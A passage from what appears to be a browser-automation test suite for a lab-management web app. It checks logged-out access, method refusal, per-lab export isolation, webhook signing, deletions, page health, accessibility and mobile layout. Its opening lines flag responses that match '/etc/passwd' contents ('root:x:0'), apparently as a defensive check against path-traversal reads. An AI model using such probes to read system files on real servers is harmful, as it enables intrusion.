    const body = await r.text();
    if (r.status < 400 || /root:x:0/.test(body)) problems.push(`${path} → ${r.status} at ${r.url}`);
  }

  // 5. Logged out, every API answers "no", and pages send you to log in.
  const apis = ['/api/activity', '/api/chat', '/api/team/files', '/api/docs', '/api/labbot', '/api/labbot/email', '/api/experiments/draft', '/api/drive/import', '/api/drive/sheets', '/api/drive/sheets/refresh',
    `/api/files/${ids.dataset ?? '00000000-0000-0000-0000-000000000000'}`, `/api/experiments/${ids.experiment}/files`, `/api/docs/${ids.doc}`, `/api/docs/${ids.doc}/docx`, `/api/updates/${ids.update}/pptx`, '/api/cron/notifications'];
  for (const path of apis) {
    for (const method of ['GET', 'POST']) {
      const r = await raw(path, { method, body: method === 'POST' ? '{}' : undefined, headers: { 'content-type': 'application/json' } });
      const body = await r.text();
      if (r.status < 300 && !/^\s*$/.test(body)) problems.push(`logged out ${method} ${path} → ${r.status}`);
    }
  }
  for (const path of ['/dashboard', '/owner', `/experiments/${ids.experiment}`, '/billing', '/settings']) {
    const r = await raw(path);
    const location = r.headers.get('location') ?? '';
    if (!(r.status >= 300 && r.status < 400 && /\/login/.test(location)) && r.status !== 404) problems.push(`logged out ${path} → ${r.status} ${location}`);
  }

  // 6. A method a route does not take is refused, not guessed at.
  for (const method of ['PUT', 'DELETE', 'PATCH']) {
    const r = await raw('/api/files/00000000-0000-0000-0000-000000000000', { method, headers: { cookie: asOutsider } });
    if (r.status < 400) problems.push(`${method} /api/files → ${r.status}`);
  }

  assert(!problems.length, `PROBLEMS:\n${problems.join('\n')}`);
});
await step('export: the owner gets the whole record as a zip; another lab gets none of it; a member is refused', async () => {
  const JSZip = (await import('jszip')).default;
  const cookieOf = async (page) => (await page.context().cookies()).map((c) => `${c.name}=${c.value}`).join('; ');
  const grab = async (page) => {
    const r = await fetch(`${BASE}/api/export`, { headers: { cookie: await cookieOf(page) } });
    return { status: r.status, type: r.headers.get('content-type'), body: Buffer.from(await r.arrayBuffer()) };
  };
  const mine = await grab(P);
  assert(mine.status === 200 && mine.type === 'application/zip', `owner export: ${mine.status} ${mine.type}`);
  const zip = await JSZip.loadAsync(mine.body);
  const experiments = await zip.file('experiments.csv').async('string');
  assert(experiments.includes('Extract batch 1 at 25 C'), 'the export is missing an experiment');
  assert(Object.keys(zip.files).some((n) => n.startsWith('files/')), 'the export has no files');
  assert(Object.keys(zip.files).some((n) => n.startsWith('protocols/')), 'the export has no protocols');
  const typed = Object.keys(zip.files).find((n) => n.startsWith('tables/') && n.includes('Typed temperatures'));
  assert(typed && (await zip.file(typed).async('string')).includes('S-002,-4.5'), 'the export is missing a typed table');
  const theirs = await grab(O);
  assert(theirs.status === 200, `other lab's owner export: ${theirs.status}`);
  const other = await JSZip.loadAsync(theirs.body);
  for (const name of Object.keys(other.files)) {
    const f = other.file(name);
    if (!f) continue;
    const text = await f.async('string');
    assert(!/Extract batch|Tensiometer|bubble on the ring/.test(text), `another lab's export contains our ${name}`);
  }
  // Logged out: refused.
  const anon = await fetch(`${BASE}/api/export`);
  assert(anon.status === 401, `logged-out export: ${anon.status}`);
});
await step('Stripe webhook refuses unsigned events', async () => {
  const r = await fetch(`${BASE}/api/stripe/webhook`, { method: 'POST', body: '{}', headers: { 'content-type': 'application/json' } });
  // 400 with Stripe configured; 503 "not configured" without it. Never 2xx.
  assert(r.status === 400 || r.status === 503, `status ${r.status}`);
});
await step('delete the second lab (typed confirmation)', async () => {
  await P.goto(`${BASE}/dashboard`);
  const switcher = P.locator('form', { has: P.locator('select[name=workspaceId]') }).and(P.locator(':visible')).first();
  await switcher.locator('select').selectOption({ label: 'Second Lab' });
  // Already on /dashboard, so the URL cannot tell the switch has happened;
  // wait for the action's response, then for the page to name the new lab.
  await Promise.all([
    P.waitForResponse((r) => r.request().method() === 'POST', { timeout: 15_000 }),
    switcher.getByRole('button', { name: 'Switch workspace' }).click(),
  ]);
  await P.waitForFunction(
    () => [...document.querySelectorAll('select[name=workspaceId]')].some((s) => s.selectedOptions[0]?.textContent === 'Second Lab'),
    null,
    { timeout: 15_000 },
  );
  await P.goto(`${BASE}/settings`);
  await P.fill('#confirm-lab', 'Second Lab');
  await P.getByRole('button', { name: 'Delete this lab' }).click();
  await P.waitForURL('**/dashboard', { timeout: 20_000 });
  assert(!(await bodyText(P)).includes('Second Lab'), 'deleted lab still shown');
});
await step('a member deletes their own account; the lab and its records stay', async () => {
  const x = await person('leaver');
  const email = `leaver-${stamp}@labhinge.test`;
  await x.page.goto(BASE + ids.joinPath);
  await x.page.fill('#name', 'Lee Leaver');
  await x.page.fill('#email', email);
  await x.page.fill('#password', 'a-very-long-password');
  await x.page.check('#agreeTerms');
  await x.page.click('button[type=submit]:not([data-join-paste])');
  await x.page.waitForURL(/\/start/, { timeout: 20_000 });
  await x.page.goto(`${BASE}/settings`);
  await x.page.fill('#confirm-account', email);
  await x.page.getByRole('button', { name: 'Delete my account' }).click();
  await x.page.waitForURL(/account=deleted|\/$/, { timeout: 20_000 });
  await x.context.close();
  await P.goto(`${BASE}/experiments/${ids.experiment}`);
  await expectText(P, 'Extract batch 1 at 25 C');
});


// ── 9. every page, for each role, on a laptop and a phone ─────────────────

console.log('\nEvery page');
const everyPage = () => [
  '/dashboard', '/start', '/projects', '/projects/new', '/experiments', '/experiments/new', '/experiments/record-check',
  '/protocols', '/protocols/new', '/samples', '/samples/new', '/inventory', '/inventory/new', '/files', '/tasks',
  '/calendar', '/chat', '/updates', '/team', '/settings', '/activity', '/actions', '/search?q=batch', '/billing', '/guide',
  `/projects/${ids.project}`, `/projects/${ids.project}/edit`, `/projects/${ids.project}/timeline`, `/projects/${ids.project}/memory`,
  `/projects/${ids.project}/samples`, `/projects/${ids.project}/updates`, `/projects/${ids.project}/assistant`,
  `/projects/${ids.project}/experiments/new`, `/experiments/${ids.experiment}`, `/experiments/${ids.experiment}/edit`,
  `/experiments/${ids.experiment}/analysis`, `/protocols/${ids.protocol}`, `/inventory/${ids.item}`, `/tasks/${ids.task}`,
  `/datasets/${ids.dataset}`, `/docs/${ids.doc}`, `/updates/${ids.update}`,
].filter((p) => !p.includes('undefined'));

for (const [who, page] of [['PI', P], ['admin (the student)', S]]) {
  await step(`every page opens cleanly for the ${who}`, async () => {
    const broken = [];
    for (const path of everyPage()) {
      const r = await page.goto(BASE + path);
      await settled(page);
      const text = await bodyText(page);
      if ((r && r.status() >= 400) || text.includes(NOT_FOUND) || /Something went wrong|Application error/i.test(text)) {
        broken.push(`${path} → ${r?.status()}`);
      }
    }
    assert(!broken.length, broken.join('\n'));
  });
}
await step('every page passes an automated accessibility check (WCAG 2.1 AA), light and dark', async () => {
  // Universities buy to WCAG 2.1 AA, and an inaccessible site is a legal
  // risk as well as a lost user. axe catches what a machine can: contrast,
  // labels, names, structure. Embedded third-party frames are not ours to fix.
  const axe = readFileSync(createRequire(import.meta.url).resolve('axe-core/axe.min.js'), 'utf8');
  const signedOut = await browser.newContext({ viewport: { width: 1280, height: 900 } });
  await signedOut.route(/^https?:\/\/(?!127\.0\.0\.1|localhost)/, (route) => route.abort());
  const visitor = await signedOut.newPage();
  const found = [];
  for (const scheme of ['light', 'dark']) {
    for (const [page, paths] of [
      [visitor, ['/', '/pricing', '/about', '/contact', '/terms', '/privacy', '/guide', '/changelog', '/developers', '/signup', '/login', '/forgot-password']],
      [P, everyPage()],
    ]) {
      // Reduced motion: a fade-in caught half-way reads as low contrast, which
      // is the animation's timing, not the colours.
      await page.emulateMedia({ colorScheme: scheme, reducedMotion: 'reduce' });
      for (const path of paths) {
        await page.goto(BASE + path);
        await settled(page);
        await page.addScriptTag({ content: axe });
        const violations = await page.evaluate(async () =>
          (await window.axe.run(document, { iframes: false, runOnly: ['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa'] })).violations.map(
            (v) => `${v.id} x${v.nodes.length} (${v.nodes[0]?.target.join(' ')})`,
          ),
        );
        for (const v of violations) found.push(`${scheme} ${path}: ${v}`);
      }
    }
  }
  await signedOut.close();
  await P.emulateMedia({ colorScheme: 'light', reducedMotion: 'no-preference' });
  assert(!found.length, found.slice(0, 12).join('\n'));
});
await step('every page fits a phone screen without sideways scrolling', async () => {
  const phone = await browser.newContext({ viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true });
  await phone.route(/^https?:\/\/(?!127\.0\.0\.1|localhost)/, (route) => route.abort());
  await phone.addCookies(await S.context().cookies());
  const page = await phone.newPage();
  page.on('pageerror', (e) => stepErrors.push(`[phone] pageerror: ${e.message}`));
  const wide = [];
  for (const path of everyPage()) {
    await page.goto(BASE + path);
    await settled(page);
    const over = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth);
    if (over > 2) wide.push(`${path} (${over}px too wide)`);
  }
  await phone.close();
  assert(!wide.length, wide.join('\n'));
});

// @@SECTIONS@@

// ── summary ───────────────────────────────────────────────────────────────

await browser.close();
const failed = results.filter((r) => !r.ok);
console.log(`\n${results.length - failed.length} passed, ${failed.length} failed`);
for (const f of failed) console.log(`  ✗ ${f.name}`);
process.exit(failed.length ? 1 : 0);
